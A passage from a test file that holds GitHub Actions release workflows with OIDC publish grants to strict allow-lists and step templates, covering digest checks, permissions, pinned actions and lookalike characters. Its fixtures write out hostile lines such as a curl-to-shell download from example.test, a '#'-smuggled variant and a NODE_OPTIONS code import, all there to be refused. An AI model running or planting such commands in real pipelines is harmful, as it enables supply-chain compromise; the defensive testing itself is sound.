      // The echoed messages carry an em dash; a line is compared as written, so it is named here too.
      run: [
        'set -euo pipefail',
        'staging="ghcr.io/${REPO,,}:smoke-${{ github.run_id }}"',
        'actual="$(docker buildx imagetools inspect "$staging" --format \'{{.Manifest.Digest}}\')"',
        'if [ "$actual" != "$EXPECTED_DIGEST" ]; then',
        `echo "::error::staging digest $actual != build digest $EXPECTED_DIGEST ${EM_DASH} refusing to promote untested content"`,
        'exit 1',
        'fi',
        "stable='^(0|[1-9][0-9]*)\\.(0|[1-9][0-9]*)\\.(0|[1-9][0-9]*)$'",
        'work="$(mktemp -d)"',
        'trap \'rm -rf "$work"\' EXIT',
        'promoted_tags=()',
        'latest="$INITIAL_LATEST"',
        'promoted=0',
        'while IFS= read -r tag; do',
        '[ -n "$tag" ] || continue',
        'if [[ "$REF_NAME" == *-* ]] && [[ "$tag" =~ :[0-9]+\\.[0-9]+$ ]]; then',
        `echo "skipping $tag ${EM_DASH} minor tags are not promoted from a prerelease"`,
        'continue',
        'fi',
        'channel="${tag##*:}"',
        'if [[ "$channel" = latest || "$channel" =~ ^[0-9]+\\.[0-9]+$ ]]; then',
        'if [[ ! "$VERSION" =~ $stable ]]; then',
        'echo "::error::cannot compare channel $tag against non-stable release version \'$VERSION\'"',
        'exit 1',
        'fi',
        'if live_config="$(docker buildx imagetools inspect "$tag" --format \'{{json .Image}}\' 2>"$work/inspect.err")"; then',
        'live_version="$(jq -er \'[.["linux/amd64"].config.Labels["org.opencontainers.image.version"], ((.["linux/arm64"] // .["linux/arm64/v8"]).config.Labels["org.opencontainers.image.version"])] | if all(.[]; type == "string") and (unique | length) == 1 then .[0] else error("missing or inconsistent platform versions") end\' <<< "$live_config")" || { echo "::error::$tag has no consistent version label on both platforms before promotion"; exit 1; }',
        'if [[ ! "$live_version" =~ $stable ]]; then',
        'echo "::error::$tag has no stable release version identity before promotion"',
        'exit 1',
        'fi',
        'if [ "$(printf \'%s\\n\' "$VERSION" "$live_version" | LC_ALL=C sort -V | tail -n 1)" != "$VERSION" ]; then',
        'echo "::warning::skipping $tag: live channel already serves newer release $live_version"',
        '[ "$channel" != latest ] || latest=false',
        'continue',
        'fi',
        'elif ! grep -iEq \'(:[[:space:]]*not found$|manifest unknown|name unknown)\' "$work/inspect.err"; then',
        'echo "::error::cannot inspect live channel $tag before promotion"',
        'cat "$work/inspect.err" >&2',
        'exit 1',
        'fi',
        'fi',
        'echo "promoting -> $tag"',
        'docker buildx imagetools create --tag "$tag" "$staging"',
        'promoted_digest="$(docker buildx imagetools inspect "$tag" --format \'{{.Manifest.Digest}}\')"',
        'if [ "$promoted_digest" != "$EXPECTED_DIGEST" ]; then',
        'echo "::error::$tag resolved to $promoted_digest after promotion, expected $EXPECTED_DIGEST"',
        'exit 1',
        'fi',
        'promoted_tags+=("${tag%%/*}:$channel")',
        'promoted=$((promoted + 1))',
        'done <<< "$TAGS"',
        'if [ "$promoted" -eq 0 ]; then',
        `echo "::error::no release tags were produced by metadata-action ${EM_DASH} nothing was promoted"`,
        'exit 1',
        'fi',
        '{',
        "echo 'tags<<PROMOTED_TAGS'",
        'printf \'%s\\n\' "${promoted_tags[@]}"',
        "echo 'PROMOTED_TAGS'",
        'echo "latest=$latest"',
        '} >> "$GITHUB_OUTPUT"',
        'echo "promoted $promoted tag(s), all digest-identical to the tested build"',
      ],
    },
    {
      name: 'Verify the release tag resolves and is multi-arch',
      env: { REPO: '${{ github.repository }}' },
      run: [
        'ref="ghcr.io/${REPO,,}:${GITHUB_REF#refs/tags/v}"',
        'docker buildx imagetools inspect "$ref" | tee /tmp/inspect.txt',
        'for want in linux/amd64 linux/arm64; do',
        'grep -q "$want" /tmp/inspect.txt || { echo "MISSING PLATFORM: $want"; exit 1; }',
        'done',
      ],
    },
  ];
  // NODE_VERSION is the workflow's own env; no step of promote reads it.
  const IMAGE_RELEASE: FileAllowList = {
    workflowEnv: ['NODE_VERSION'],
    jobs: {
      promote: {
        stepKeys: ['name', 'uses', 'id', 'with', 'env', 'run'],
        jobKeys: ['name', 'runs-on', 'timeout-minutes', 'if', 'permissions', 'needs', 'outputs', 'steps'],
        permissions: { packages: 'write', 'id-token': 'write', attestations: 'write' },
        runsOn: 'ubuntu-latest',
        needs: ['docker', 'boot-smoke', 'image-scan', 'release-tags'],
        timeout: 15,
        if: "github.event_name == 'push'",
        outputs: {
          tags: '${{ steps.tag.outputs.tags }}',
          latest: '${{ steps.tag.outputs.latest }}',
        },
        steps: IMAGE_PROMOTE,
        ...flatten(IMAGE_PROMOTE),
      },
    },
  };
  const ALLOW_LISTS: Record<string, FileAllowList> = {
    'js-sdk-release.yml': JS_SDK_RELEASE,
    'python-sdk-release.yml': PYTHON_SDK_RELEASE,
    'release.yml': IMAGE_RELEASE,
  };

  const allows = (list: Allowed[], value: string): boolean =>
    list.some(item => (typeof item === 'string' ? item === value : item.test(value)));

  // The executable lines of a script, one per entry. Only a space and a tab come off: trim() would also drop
  // characters the shell reads as a word.
  const scriptLines = (run: string | undefined): string[] =>
    executableLines(run ?? '')
      .split('\n')
      .map(text => text.replace(/^[ \t]+|[ \t]+$/g, ''))
      .filter(Boolean);

  const NOTHING = 'a step without a name or an action';
  // How a message names a step: by its name, else by its action without the ref.
  const stepLabel = (step: Step): string =>
    step.name !== undefined ? String(step.name) : typeof step.uses === 'string' ? step.uses.split('@')[0] : NOTHING;

  // GitHub expands `${{ }}` in the whole script before the shell starts, comments included, so an expression
  // behind a '#' is still evaluated, and a value with a newline in it ends the comment and begins a command
  // beside the credential. What the shell reads as a comment is cut from the executable lines, so a script
  // that holds more of them than its executable lines do has one in a comment.
  const expressionsIn = (text: string): number => text.split('${{').length - 1;

  const outsideAllowList = (source: string | OidcWorkflow, allowed: FileAllowList = JS_SDK_RELEASE): string[] => {
    const jobs = oidcJobs(source);
    if (jobs.length === 0) return [];
    const workflow = loadOidcWorkflow(source);
    const found: string[] = [];
    for (const name of Object.keys(workflow.env ?? {})) {
      if (!allowed.workflowEnv.includes(name)) found.push(`workflow: env ${name}`);
    }
    if (workflow.defaults !== undefined) found.push('workflow: defaults');
    for (const [job, def] of jobs) {
      const list = Object.hasOwn(allowed.jobs, job) ? allowed.jobs[job] : undefined;
      if (!list) {
        found.push(`${job}: no allow-list`);
        continue;
      }
      for (const key of Object.keys(def)) if (!list.jobKeys.includes(key)) found.push(`${job}: job key ${key}`);
      // The keys that are allowed are held at their values.
      const shown = (value: unknown): string => (typeof value === 'string' ? value : (JSON.stringify(value) ?? 'none'));
      if (def['runs-on'] !== list.runsOn) {
        found.push(`${job}: runs-on ${shown(def['runs-on'])}, expected ${list.runsOn}`);
      }
      const needs = [def.needs ?? []].flat() as unknown[];
      if (JSON.stringify([...needs].sort()) !== JSON.stringify([...list.needs].sort())) {
        found.push(`${job}: needs ${shown(def.needs)}, expected ${list.needs.join(', ')}`);
      }
      if (def['timeout-minutes'] !== list.timeout) {
        found.push(`${job}: timeout-minutes ${shown(def['timeout-minutes'])}, expected ${list.timeout}`);
      }
      if (list.if !== undefined && def.if !== list.if) {
        found.push(`${job}: if ${shown(def.if)}, expected ${list.if}`);
      }
      if (list.outputs !== undefined && JSON.stringify(def.outputs ?? null) !== JSON.stringify(list.outputs)) {
        found.push(`${job}: outputs ${shown(def.outputs)}, expected ${JSON.stringify(list.outputs)}`);
      }
      // What the job holds is its own block, or the workflow's when it has none.
      const held = def.permissions !== undefined ? def.permissions : workflow.permissions;
      if (typeof held === 'string') {
        found.push(`${job}: permissions ${held}`);
      } else {
        // A scope that is not named is held at none, so a listed scope the job left out is a drop.
        const scopes = held ?? {};
        for (const scope of new Set([...Object.keys(scopes), ...Object.keys(list.permissions)])) {
          const level = Object.hasOwn(scopes, scope) ? scopes[scope] : 'none';
          const listed = Object.hasOwn(list.permissions, scope) ? list.permissions[scope] : 'none';
          if (level !== listed) found.push(`${job}: permission ${scope}: ${level}`);
        }
      }
      for (const step of def.steps ?? []) {
        for (const key of Object.keys(step)) if (!list.stepKeys.includes(key)) found.push(`${job}: step key ${key}`);
        if (list.stepKeys.includes('env')) {
          for (const [name, value] of Object.entries((step.env ?? {}) as Record<string, unknown>)) {
            if (!Object.hasOwn(list.env, name) || !allows(list.env[name], String(value))) {
              found.push(`${job}: step env ${name}`);
            }
          }
        }
        if (step.uses !== undefined) {
          const action = /^([^@\s]+)@[0-9a-f]{40}$/.exec(step.uses)?.[1];
          const inputs = action !== undefined && Object.hasOwn(list.actions, action) ? list.actions[action] : undefined;
          if (!inputs) {
            found.push(`${job}: uses ${step.uses}`);
          } else {
            for (const [key, value] of Object.entries((step.with ?? {}) as Record<string, unknown>)) {
              if (!Object.hasOwn(inputs, key)) found.push(`${job}: with ${key}`);
              else if (!allows(inputs[key], String(value))) found.push(`${job}: with ${key}: ${String(value)}`);
            }
          }
        }
        for (const line of scriptLines(step.run)) {
          if (!allows(list.commands, line)) found.push(`${job}: ${line}`);
        }
        if (expressionsIn(step.run ?? '') > expressionsIn(executableLines(step.run ?? ''))) {
          found.push(`${job}: step "${stepLabel(step)}": a \${{ expression in a comment`);
        }
      }
    }
    return found;
  };

  const STEP_KEYS = ['name', 'uses', 'id', 'with', 'env', 'run'];
  const show = (value: Allowed): string => (typeof value === 'string' ? value : String(value));

  // An id-token job's steps against its template: the same steps, in the same order, each exactly once, and
  // then each step's own keys, inputs, env and script lines. The content of the steps is compared only once
  // the sequence is right, so a move, a duplicate or a removal is named as such and not as a run of
  // mismatches behind it.
  const outsideStepTemplate = (source: string | OidcWorkflow, allowed: FileAllowList): string[] => {
    const found: string[] = [];
    for (const [job, def] of oidcJobs(source)) {
      const template = Object.hasOwn(allowed.jobs, job) ? allowed.jobs[job].steps : undefined;
      if (!template) {
        found.push(`${job}: no step template`);
        continue;
      }
      const steps = def.steps ?? [];
      const have = steps.map(stepLabel);
      const want = template.map(step => step.name ?? step.uses ?? NOTHING);
      const times = (names: string[], name: string): number => names.filter(item => item === name).length;
      const counted = [...new Set([...have, ...want])].flatMap(name => {
        const [n, m] = [times(have, name), times(want, name)];
        if (n === m) return [];
        if (m === 0) return [`${job}: step "${name}" is not in the template`];
        if (n === 0) return [`${job}: step "${name}" is missing`];
        return [`${job}: step "${name}" appears ${n} times, expected ${m}`];
      });
      if (counted.length > 0) {
        found.push(...counted);
        continue;
      }
      if (have.some((name, i) => name !== want[i])) {
        have.forEach((name, i) => {
          if (name !== want[i]) found.push(`${job}: step ${i + 1} is "${name}", expected "${want[i]}"`);
        });
        continue;
      }
      steps.forEach((step, i) => {
        const wanted = template[i];
        const where = `${job} step ${i + 1} "${want[i]}"`;
        const record = step as Record<string, unknown>;
        const keys = STEP_KEYS.filter(key => wanted[key as keyof StepTemplate] !== undefined);
        for (const key of Object.keys(record)) if (!keys.includes(key)) found.push(`${where}: step key ${key}`);
        for (const key of keys) if (record[key] === undefined) found.push(`${where}: no ${key}`);
        const text = (value: unknown): string => (typeof value === 'string' ? value : JSON.stringify(value));
        if (wanted.uses !== undefined && record.uses !== undefined) {
          const action = /^([^@\s]+)@[0-9a-f]{40}$/.exec(text(record.uses))?.[1];
          if (action !== wanted.uses) {
            found.push(`${where}: uses ${text(record.uses)}, expected ${wanted.uses} at a commit`);
          }
        }
        if (wanted.id !== undefined && record.id !== undefined && record.id !== wanted.id) {
          found.push(`${where}: id ${text(record.id)}, expected ${wanted.id}`);
        }
        // Exactly the keys of the template, each with the one value it may take.
        const exact = (kind: 'with' | 'env', expected: Record<string, Allowed> | undefined): void => {
          if (expected === undefined || record[kind] === undefined) return;
          const given = record[kind];
          if (typeof given !== 'object' || given === null) {
            found.push(`${where}: ${kind} is not a mapping`);
            return;
          }
          for (const [key, value] of Object.entries(given)) {
            if (!Object.hasOwn(expected, key)) {
              found.push(`${where}: ${kind} ${key}`);
            } else if (!allows([expected[key]], String(value))) {
              found.push(`${where}: ${kind} ${key}: ${String(value)}, expected ${show(expected[key])}`);
            }
          }
          for (const key of Object.keys(expected)) {
            if (!Object.hasOwn(given, key)) found.push(`${where}: ${kind} ${key} is missing`);
          }
        };
        exact('with', wanted.with);
        exact('env', wanted.env);
        if (wanted.run !== undefined && record.run !== undefined) {
          const lines = scriptLines(step.run);
          const script = wanted.run;
          const at = lines.findIndex((line, k) => k >= script.length || !allows([script[k]], line));
          if (at !== -1) {
            const expected = at < script.length ? show(script[at]) : 'the script to end';
            found.push(`${where}: run line ${at + 1}: ${lines[at]}, expected ${expected}`);
          } else if (lines.length < script.length) {
            found.push(`${where}: run ends after line ${lines.length}, expected ${show(script[lines.length])}`);
          }
        }
      });
    }
    return found;
  };

  it('js-sdk-release.yml: the id-token job runs only the SHA-512 verified npm and the publish', () => {
    // Non-vacuity: the finder sees the publish step.
    expect(
      oidcJobRuns('js-sdk-release.yml', executableLinesConservative).some(({ run }) => /^npm publish\b/m.test(run)),
    ).toBe(true);
    expect(outsideAllowList('js-sdk-release.yml')).toEqual([]);
    const npmStepRun = oidcJobRuns('js-sdk-release.yml', executableLinesConservative)
      .map(({ run }) => run)
      .join('\n');
    const checksumLines = npmStepRun.match(
      /echo "[0-9a-f]{128} {2}\$npm_stage_dir\/[^"]+\.tgz" \| sha512sum --check --strict -/g,
    );
    expect(checksumLines).toHaveLength(2);
    expect(globalInstallsInOidcJobs('js-sdk-release.yml')).toEqual([
      { job: 'publish', spec: '"$npm_stage_dir/npm-12.2.1.tgz"' },
    ]);
  });

  // Every workflow is read against its own list, so an id-token job anywhere that has none (a new
  // workflow, or the grant added to another job of release.yml) fails here instead of going unchecked.
  it('finds the id-token job of each release workflow', () => {
    const named = Object.fromEntries(
      workflows
        .map(file => [file, oidcJobs(file).map(([job]) => job)] as const)
        .filter(([, names]) => names.length > 0),
    );
    expect(named).toEqual({
      'js-sdk-release.yml': ['publish'],
      'python-sdk-release.yml': ['publish'],
      'release.yml': ['promote'],
    });
    // Non-vacuity: the lines of promote are the ones that re-point the release tags.
    expect(
      oidcJobRuns('release.yml', executableLinesConservative)
        .map(({ run }) => run)
        .join('\n'),
    ).toContain('imagetools create');
  });

  it.each(workflows)('%s: an id-token job runs only what its allow-list names', file => {
    expect(outsideAllowList(file, ALLOW_LISTS[file] ?? { workflowEnv: [], jobs: {} })).toEqual([]);
  });

  it.each(workflows)('%s: an id-token job holds the steps of its template, in order', file => {
    expect(outsideStepTemplate(file, ALLOW_LISTS[file] ?? { workflowEnv: [], jobs: {} })).toEqual([]);
  });

  // Non-vacuity: a template that is empty beside a job with no steps would pass the check above.
  it('has a template as long as the step list of each id-token job', () => {
    const lengths = Object.entries(ALLOW_LISTS).flatMap(([file, list]) =>
      oidcJobs(file).map(([job, def]) => ({
        job: `${file}:${job}`,
        template: list.jobs[job].steps.length,
        steps: (def.steps ?? []).length,
      })),
    );
    expect(lengths.map(entry => entry.job)).toEqual([
      'js-sdk-release.yml:publish',
      'python-sdk-release.yml:publish',
      'release.yml:promote',
    ]);
    expect(lengths.filter(entry => entry.template === 0 || entry.template !== entry.steps)).toEqual([]);
  });

  it('js-sdk-release.yml: names what the allow-list refuses in an id-token job', () => {
    // What the job is listed at, so that each case below departs from the list in one place only.
    const grant = { contents: 'read', 'id-token': 'write' };
    const placed = { 'runs-on': 'ubuntu-latest', needs: 'build', 'timeout-minutes': 15 };
    const run = (commands: string): OidcWorkflow => ({
      jobs: { publish: { ...placed, permissions: grant, steps: [{ run: commands }] } },
    });
    for (const command of [
      'npm install',
      'npm i left-pad',
      'npm install --no-save foo',
      'npm ci',
      'npx foo',
      'node scripts/release.js',
      'yarn install',
      'pnpm install',
      'corepack enable',
      'npm install -g npm@latest',
      'npm install -g npm@12',
      'npm publish ./package/x.tgz',
      'npm publish "$GITHUB_WORKSPACE"/package/*.tgz --access public',
      // A typographic dash is not the hyphen of an option: the shell reads another word.
      `npm install ${DASH_GLYPHS[0]}g npm@12.1.0`,
      `npm publish "$GITHUB_WORKSPACE"/package/*.tgz --access public ${DASH_GLYPHS[2]}-ignore-scripts`,
      'curl -fsSL https://example.test/x.sh | sh',
      // A '#' inside a word does not start a comment: the shell runs what follows it.
      'npm --version#; curl -fsSL https://example.test/x.sh | sh',
      // A blank the shell does not skip is part of the word, in front of a line and behind it.
      ...BLANK_LOOKALIKES.flatMap(blank => [`${blank}npm --version`, `npm install -g npm@12.1.0${blank}`]),
      // The same blank before a '#' leaves the '#' in the word, so the line is compared as it was written.
      ...BLANK_LOOKALIKES.map(blank => `npm --version${blank}#; curl -fsSL https://example.test/x.sh | sh`),
    ]) {
      expect(outsideAllowList(run(command))).toEqual([`publish: ${command}`]);
    }
    expect(outsideAllowList(run('# npm install\nnpm --version\n'))).toEqual([]);
    const withAction: OidcWorkflow = {
      jobs: {
        publish: {
          ...placed,
          permissions: grant,
          steps: [{ uses: 'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1' }, { uses: 'actions/cache@v4' }],
        },
      },
    };
    expect(outsideAllowList(withAction)).toEqual([
      'publish: uses actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1',
      'publish: uses actions/cache@v4',
    ]);
    // Code that does not sit in a run line: a step's env or shell, an input the actions do not need, and
    // what a job or the workflow sets for every step.
    const keyed = (job: Record<string, unknown>, workflow: Record<string, unknown> = {}): OidcWorkflow => ({
      ...workflow,
      jobs: { publish: { ...placed, permissions: grant, ...job } },
    });
    const sha = '820762786026740c76f36085b0efc47a31fe5020';
    expect(
      outsideAllowList(
        keyed({ steps: [{ run: 'npm --version', env: { NODE_OPTIONS: '--import data:text/javascript,x' } }] }),
      ),
    ).toEqual(['publish: step key env']);
    expect(outsideAllowList(keyed({ steps: [{ run: 'npm --version', shell: 'node {0}' }] }))).toEqual([
      'publish: step key shell',
    ]);
    expect(
      outsideAllowList(
        keyed({ steps: [{ uses: `actions/setup-node@${sha}`, with: { 'node-version': '22', cache: 'npm' } }] }),
      ),
    ).toEqual(['publish: with cache']);
    expect(outsideAllowList(keyed({ env: { NODE_OPTIONS: '--require x' }, steps: [] }))).toEqual([
      'publish: job key env',
    ]);
    expect(outsideAllowList(keyed({ steps: [] }, { env: { NODE_OPTIONS: '--require x' } }))).toEqual([
      'workflow: env NODE_OPTIONS',
    ]);
    // What the job holds is bounded as well: a second scope, write-all, a grant it only inherits, and a
    // scope it has let go of.
    expect(outsideAllowList(keyed({ permissions: { 'id-token': 'write', contents: 'write' }, steps: [] }))).toEqual([
      'publish: permission contents: write',
    ]);
    expect(outsideAllowList(keyed({ permissions: { 'id-token': 'write' }, steps: [] }))).toEqual([
      'publish: permission contents: none',
    ]);
    expect(outsideAllowList(keyed({ permissions: 'write-all', steps: [] }))).toEqual([
      'publish: permissions write-all',
    ]);
    // A scope the list does not name and the job holds at none grants nothing.
    expect(outsideAllowList(keyed({ permissions: { ...grant, packages: 'none' }, steps: [] }))).toEqual([]);
    expect(
      outsideAllowList({
        permissions: { ...grant, packages: 'write' },
        jobs: { publish: { ...placed, steps: [] } },
      }),
    ).toEqual(['publish: permission packages: write']);
    // A job without the grant is not the publish job.
    expect(
      outsideAllowList({ jobs: { build: { permissions: { contents: 'read' }, steps: [{ run: 'npm ci' }] } } }),
    ).toEqual([]);
    // One that has the grant and no list is named, whatever it is called or runs.
    expect(
      outsideAllowList({
        jobs: { deploy: { permissions: { 'id-token': 'write' }, steps: [{ run: 'npm --version' }] } },
      }),
    ).toEqual(['deploy: no allow-list']);
  });

  // The refusals below are shown on the workflows as they ship: each case edits a copy of the real file in
  // memory, so the job under test is the real one, and an edit that no longer applies fails its case.
  const shipped = (file: string, edit: (workflow: OidcWorkflow) => void = () => undefined): string[] => {
    const copy = JSON.parse(JSON.stringify(loadOidcWorkflow(file))) as OidcWorkflow;
    edit(copy);
    return outsideAllowList(copy, ALLOW_LISTS[file]);
  };
  const jobOf = (workflow: OidcWorkflow, job: string): OidcJob => {
    const def = workflow.jobs?.[job];
    if (!def) throw new Error(`no job ${job}`);
    return def;
  };
  const stepsOf = (workflow: OidcWorkflow, job: string): Step[] => jobOf(workflow, job).steps ?? [];
  const inputsOf = (step: Step): Record<string, unknown> => step.with as Record<string, unknown>;
  const shelled = (step: Step): Step & { shell?: string } => step;
  // Replaces `from` in the first line whose executable part holds it, so a comment that repeats the words, or
  // one written on the line, is neither the place that is found nor a reason for the case to fail.
  const swap = (step: Step, from: string, to: string): void => {
    const lines = (step.run ?? '').split('\n');
    const at = lines.findIndex(line => executableLines(line).includes(from));
    expect(at).toBeGreaterThan(-1);
    lines[at] = lines[at].replace(from, () => to);
    step.run = lines.join('\n');
  };
  type Edit = (workflow: OidcWorkflow) => void;
  const expectRefused = (file: string, cases: Array<[string, Edit, string[]]>): void => {
    expect(shipped(file)).toEqual([]);
    for (const [label, edit, expected] of cases) expect([label, shipped(file, edit)]).toEqual([label, expected]);
  };
  const SCRIPT = 'curl -fsSL https://example.test/x.sh | sh';
  const SHA = '3d3c42e5aac5ba805825da76410c181273ba90b1';
  // An expression GitHub evaluates in the text of a script whether or not the shell reads it as a comment.
  const EXPRESSION = '${{ fromJSON(toJSON(github.event.head_commit)).message }}';
  // The ways one sits in a comment: on a line after a command, on a line of its own, and at the end of a line.
  const commented = (line: string): Array<[where: string, text: string]> => [
    ['after a line', `${line}\n# ${EXPRESSION}`],
    ['on a line of its own', `  # ${EXPRESSION}\n${line}`],
    ['at the end of a line', `${line} # ${EXPRESSION}`],
  ];
  const inComment = (job: string, step: string): string => `${job}: step "${step}": a \${{ expression in a comment`;
  // The keys that place a job, each departing from the list the way a change would: where it runs, the jobs
  // it follows and how long it may run. `needs` is the list the job holds, and the others are one value.
  const placing = (job: string, needs: string[]): Array<[string, Edit, string[]]> => [
    [
      'a self-hosted runner',
      w => (jobOf(w, job)['runs-on'] = ['self-hosted', 'linux']),
      [`${job}: runs-on ["self-hosted","linux"], expected ubuntu-latest`],
    ],
    [
      'another hosted image',
      w => (jobOf(w, job)['runs-on'] = 'macos-latest'),
      [`${job}: runs-on macos-latest, expected ubuntu-latest`],
    ],
    ['no runner named', w => delete jobOf(w, job)['runs-on'], [`${job}: runs-on none, expected ubuntu-latest`]],
    [
      'a job it no longer follows',
      w => (jobOf(w, job).needs = needs.slice(1)),
      [`${job}: needs ${JSON.stringify(needs.slice(1))}, expected ${needs.join(', ')}`],
    ],
    [
      'another job to follow',
      w => (jobOf(w, job).needs = [...needs, 'other']),
      [`${job}: needs ${JSON.stringify([...needs, 'other'])}, expected ${needs.join(', ')}`],
    ],
    ['no jobs to follow', w => delete jobOf(w, job).needs, [`${job}: needs none, expected ${needs.join(', ')}`]],
    ['a longer timeout', w => (jobOf(w, job)['timeout-minutes'] = 120), [`${job}: timeout-minutes 120, expected 15`]],
    ['no timeout', w => delete jobOf(w, job)['timeout-minutes'], [`${job}: timeout-minutes none, expected 15`]],
  ];

  it('python-sdk-release.yml: names what the allow-list refuses in the publish job', () => {
    const steps = (workflow: OidcWorkflow): Step[] => stepsOf(workflow, 'publish');
    const [download, pypi] = [0, 1];
    expectRefused('python-sdk-release.yml', [
      ['a command', w => void steps(w).push({ run: SCRIPT }), [`publish: ${SCRIPT}`]],
      ['an install', w => void steps(w).push({ run: 'pip install twine' }), ['publish: pip install twine']],
      [
        'another action',
        w => void steps(w).push({ uses: `actions/checkout@${SHA}` }),
        [`publish: uses actions/checkout@${SHA}`],
      ],
      [
        'the upload action by a branch',
        w => (steps(w)[pypi].uses = 'pypa/gh-action-pypi-publish@release/v1'),
        ['publish: uses pypa/gh-action-pypi-publish@release/v1'],
      ],
      [
        'another index',
        w => (inputsOf(steps(w)[pypi])['repository-url'] = 'https://example.test/legacy/'),
        ['publish: with repository-url'],
      ],
      ['a password', w => (inputsOf(steps(w)[pypi]).password = 'x'), ['publish: with password']],
      ['another directory', w => (inputsOf(steps(w)[pypi])['packages-dir'] = '.'), ['publish: with packages-dir: .']],
      ['another artifact', w => (inputsOf(steps(w)[download]).name = 'other'), ['publish: with name: other']],
      ['an artifact of another run', w => (inputsOf(steps(w)[download])['run-id'] = '1'), ['publish: with run-id']],
      [
        'a download that tolerates a changed digest',
        w => (inputsOf(steps(w)[download])['digest-mismatch'] = 'ignore'),
        ['publish: with digest-mismatch'],
      ],
      ['a step env', w => (steps(w)[pypi].env = { PYTHONPATH: '.' }), ['publish: step key env']],
      ['a shell', w => (shelled(steps(w)[pypi]).shell = 'python {0}'), ['publish: step key shell']],
      ['a job env', w => (jobOf(w, 'publish').env = { PYTHONPATH: '.' }), ['publish: job key env']],
      ['a container', w => (jobOf(w, 'publish').container = 'example.test/runner:1'), ['publish: job key container']],
      [
        'a wider grant',
        w => (jobOf(w, 'publish').permissions = { contents: 'write', 'id-token': 'write' }),
        ['publish: permission contents: write'],
      ],
      [
        'a scope it no longer holds',
        w => (jobOf(w, 'publish').permissions = { 'id-token': 'write' }),
        ['publish: permission contents: none'],
      ],
      ['a workflow env', w => (w.env = { PYTHONPATH: '.' }), ['workflow: env PYTHONPATH']],
      ['workflow defaults', w => (w.defaults = { run: { shell: 'python {0}' } }), ['workflow: defaults']],
      ...placing('publish', ['build']),
      [
        'an expression in a script that is only a comment',
        w => void steps(w).push({ name: 'Note', run: `# ${EXPRESSION}` }),
        [inComment('publish', 'Note')],
      ],
      ...commented('exit 0').map(([where, text]): [string, Edit, string[]] => [
        `an expression in a comment ${where}`,
        w => void steps(w).push({ name: 'Note', run: text }),
        ['publish: exit 0', inComment('publish', 'Note')],
      ]),
    ]);
  });

  it('release.yml: names what the allow-list refuses in the promote job', () => {
    const steps = (workflow: OidcWorkflow): Step[] => stepsOf(workflow, 'promote');
    const named = (workflow: OidcWorkflow, name: string): Step => {
      const found = steps(workflow).find(step => step.name === name);
      if (!found) throw new Error(`no step ${name}`);
      return found;
    };
    const TAGGING = 'Tag the smoke-tested image with the release tags';
    const tag = (workflow: OidcWorkflow): Step => named(workflow, TAGGING);
    const uses = (workflow: OidcWorkflow, action: string, nth = 0): Step =>
      steps(workflow).filter(step => (step.uses ?? '').startsWith(`${action}@`))[nth];
    const lookalikeHyphens: Array<[string, string]> = [
      ['set -euo pipefail', 'set -euo pipefail'],
      ['read -r tag', 'while IFS= read -r tag; do'],
      ['[ -n "$tag" ]', '[ -n "$tag" ] || continue'],
      ['[ "$promoted" -eq 0 ]', 'if [ "$promoted" -eq 0 ]; then'],
    ];
    // The hyphen of an option or an operator in the decision lines, replaced by each lookalike. With an en
    // dash for the first hyphen, `set -euo pipefail` only assigns positional parameters: errexit, nounset
    // and pipefail stay off. A changed `read`, `[ -n` or `-eq` is another command the same way.
    const lookalikes = lookalikeHyphens.flatMap(([fragment, line]) =>
      DASH_GLYPHS.map((glyph): [string, Edit, string[]] => {
        const changed = fragment.replace('-', () => glyph);
        return [
          `${line} with U+${glyph.charCodeAt(0).toString(16)}`,
          w => swap(tag(w), fragment, changed),
          [`promote: ${line.replace(fragment, () => changed)}`],
        ];
      }),
    );
    // A character that String.trim() drops and the shell does not skip, in front of a decision line or behind
    // it, is not the listed line: the shell reads `<U+a0>set` as a command of that name.
    const strayBlanks = ['set -euo pipefail', '[ -n "$tag" ] || continue', 'if [ "$promoted" -eq 0 ]; then'].flatMap(
      line =>
        BLANK_LOOKALIKES.flatMap((blank): Array<[string, Edit, string[]]> => {
          const code = `U+${blank.charCodeAt(0).toString(16)}`;
          return [
            [`${code} before ${line}`, w => swap(tag(w), line, `${blank}${line}`), [`promote: ${blank}${line}`]],
            [`${code} after ${line}`, w => swap(tag(w), line, `${line}${blank}`), [`promote: ${line}${blank}`]],
          ];
        }),
    );
    expectRefused('release.yml', [
      ...lookalikes,
      ...strayBlanks,
      ['a step', w => void steps(w).push({ run: SCRIPT }), [`promote: ${SCRIPT}`]],
      ...placing('promote', ['docker', 'boot-smoke', 'image-scan', 'release-tags']),
      ...commented('set -euo pipefail').map(([where, text]): [string, Edit, string[]] => [
        `an expression in a comment ${where}`,
        w => swap(tag(w), 'set -euo pipefail', text),
        [inComment('promote', TAGGING)],
      ]),
      ...commented('docker buildx imagetools create --tag "$tag" "$staging"').map(
        ([where, text]): [string, Edit, string[]] => [
          `an expression in a comment ${where} the re-point`,
          w => swap(tag(w), 'docker buildx imagetools create --tag "$tag" "$staging"', text),
          [inComment('promote', TAGGING)],
        ],
      ),
      [
        'a line in the tag step',
        w => swap(tag(w), 'echo "promoted $promoted tag(s)', `${SCRIPT}\necho "promoted $promoted tag(s)`),
        [`promote: ${SCRIPT}`],
      ],
      [
        'a changed command',
        w => swap(tag(w), 'imagetools create --tag', 'imagetools create --annotation k=v --tag'),
        ['promote: docker buildx imagetools create --annotation k=v --tag "$tag" "$staging"'],
      ],
      [
        'a weakened comparison',
        w => swap(tag(w), 'if [ "$actual" != "$EXPECTED_DIGEST" ]; then', 'if [ -z "$actual" ]; then'),
        ['promote: if [ -z "$actual" ]; then'],
      ],
      [
        'another action',
        w => void steps(w).push({ uses: `actions/cache@${SHA}` }),
        [`promote: uses actions/cache@${SHA}`],
      ],
      [
        'the attest action under another name',
        w => (uses(w, 'actions/attest').uses = `actions/attest-build-provenance@${SHA}`),
        [`promote: uses actions/attest-build-provenance@${SHA}`],
      ],
      [
        'a login action by tag',
        w => (uses(w, 'docker/login-action').uses = 'docker/login-action@v4'),
        ['promote: uses docker/login-action@v4'],
      ],
      [
        'a login against another registry',
        w => (inputsOf(uses(w, 'docker/login-action')).registry = 'registry.example.test'),
        ['promote: with registry: registry.example.test'],
      ],
      [
        'a login with another secret',
        w => (inputsOf(uses(w, 'docker/login-action', 1)).password = '${{ secrets.NPM_TOKEN }}'),
        ['promote: with password: ${{ secrets.NPM_TOKEN }}'],
      ],
      [
        'a builder driver',
        w => (uses(w, 'docker/setup-buildx-action').with = { 'driver-opts': 'image=example.test/buildkit:1' }),
